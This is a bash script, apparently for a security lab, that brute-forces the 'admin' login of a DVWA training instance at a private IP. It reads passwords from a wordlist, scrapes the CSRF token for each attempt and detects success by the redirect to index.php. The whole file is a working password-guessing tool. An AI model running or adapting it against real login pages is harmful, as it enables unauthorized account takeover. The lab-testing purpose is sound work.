#!/bin/bash
set -euo pipefail

SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
TARGET="${TARGET:-http://172.30.0.10}"
WORDLIST="${WORDLIST:-$SCRIPT_DIR/recon/passwords.txt}"
REPORT="${REPORT:-$SCRIPT_DIR/recon/dvwa_bruteforce.txt}"

if [[ ! -f "$WORDLIST" ]]; then
    echo "ERROR: Wordlist not found."
    echo "Set WORDLIST to a local test wordlist before running."
    exit 1
fi

mkdir -p "$(dirname "$REPORT")"
echo "===== DVWA AUTHENTICATION TEST =====" | tee "$REPORT"

while IFS= read -r PASS; do
    JAR=$(mktemp)
    PAGE=$(curl -fsS -c "$JAR" -b "$JAR" "$TARGET/login.php")
    TOKEN=$(printf '%s' "$PAGE" | grep -oP "user_token' value='\K[0-9a-f]+" || true)

    if [[ -z "$TOKEN" ]]; then
        echo "ERROR: CSRF token unavailable" | tee -a "$REPORT"
        rm -f "$JAR"
        break
    fi

    HEADERS=$(curl -s -D - -o /dev/null \
        -b "$JAR" -c "$JAR" \
        --data-urlencode "username=admin" \
        --data-urlencode "password=$PASS" \
        --data-urlencode "user_token=$TOKEN" \
        --data-urlencode "Login=Login" \
        "$TARGET/login.php")

    LOCATION=$(printf '%s\n' "$HEADERS" |
        grep -i '^Location:' | tail -1 | tr -d '\r' || true)

    if echo "$LOCATION" | grep -q 'index.php'; then
        echo "SUCCESS: admin credential verified (value withheld)" | tee -a "$REPORT"
        rm -f "$JAR"
        break
    else
        echo "Attempt failed: HTTP response did not redirect to index.php" | tee -a "$REPORT"
    fi

    rm -f "$JAR"
done < "$WORDLIST"

echo "===== TEST FINISHED =====" | tee -a "$REPORT"
